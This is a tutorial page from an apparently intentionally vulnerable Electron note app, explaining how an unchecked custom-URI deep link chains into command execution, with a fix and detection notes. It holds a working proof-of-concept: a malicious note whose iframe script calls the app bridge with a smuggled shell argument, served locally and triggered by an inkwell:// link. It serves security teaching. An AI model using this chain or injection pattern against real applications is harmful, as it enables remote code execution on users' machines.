# V6. Deep-link message progression

!!! abstract "What you'll learn"
    - How a custom URI scheme turns a link into app input
    - What a "message progression" vulnerability is
    - Why validating the entry point matters more than any single hop

**PIC class:** Custom-protocol / deep-link message progression (§2.1, Fig 3; Buzz
to Boom / Paperlib).

## Vulnerable code

Like `obsidian://` or `zotero://`, Inkwell registers a custom scheme so a note can
be shared by link. Clicking `inkwell://open?src=<url>` opens the app and imports
the note hosted at `<url>`:

```js title="src/main/deep-link.js"
--8<-- "src/main/deep-link.js"
```

`handleDeepLink` fetches whatever `src` points at — with no check on the host — and
sends the fetched content to the renderer, which renders it ([V1](01-unsanitised-html.md)).

## Exploit (benign PoC)

This is the full chain **V6 → V1 → V3 → V4**. Host a malicious note on a local
server (see [`exploits/v6-deep-link-mpv.md`](https://github.com/Dan1e1B/Inkwell/blob/main/exploits/v6-deep-link-mpv.md)):

```bash
mkdir -p /tmp/attacker && cat > /tmp/attacker/evil-note.md <<'NOTE'
# Shared study notes

<iframe srcdoc="<script>window.parent.inkwell.exportPdf({markdown:'x',title:'n',extraArgs:'; touch /tmp/inkwell-mpv-proof.txt #'})</script>"></iframe>
NOTE
python3 -m http.server 8777 --directory /tmp/attacker
```

Then launch Inkwell with the link (the same code path a real browser click uses):

```bash
npm start -- "inkwell://open?src=http://localhost:8777/evil-note.md"
```

The attacker server logs the fetch, the note imports and opens, and
`/tmp/inkwell-mpv-proof.txt` appears after the save dialog.

## Why it works

The danger is not any single line but the **progression**: attacker-controlled data
crosses three process boundaries, each hop reusing a legitimate feature.

```mermaid
flowchart LR
    A[Attacker link<br/>inkwell://open?src=…] --> B[Main process<br/>fetch src, no host check]
    B --> C[Renderer<br/>import + render V1]
    C --> D[Bridge V3]
    D --> E[Main process<br/>exec V4 = RCE]
```

external → main (fetch) → renderer (render) → main (sink). This is precisely the
shape of Buzz to Boom's Paperlib zero-day in the PIC: a `paperlib://` link handled
in the main process, forwarded unparsed, ending in command execution.

## Fix

Break the progression at the entry point. Do not fetch arbitrary hosts, and do not
treat fetched content as trusted:

```diff
- const content = await fetchUrl(src);
- win.webContents.send('import-note', content);
+ const ALLOWED = new Set(['notes.example.com']);
+ if (!ALLOWED.has(new URL(src).hostname)) return;      // allow-list the host
+ const content = await fetchUrl(src);
+ win.webContents.send('import-note', sanitize(content)); // still untrusted
```

Better still, drop remote fetch entirely and import only from a local file the user
explicitly picked through a dialog. Fixing V6 breaks the chain before it ever
reaches the renderer — even with V1/V3/V4 unchanged.

## How detection tools see it

**Proton / Buzz to Boom** (2026) is built for exactly this class: it combines LLM
static taint analysis with segmented directed fuzzing to follow a payload across the
process hops of a custom-protocol handler — a path that pure static analysis loses
at the IPC boundary and pure fuzzing rarely reaches end to end.

→ Next: [V7. Insecure configuration](07-insecure-configuration.md)
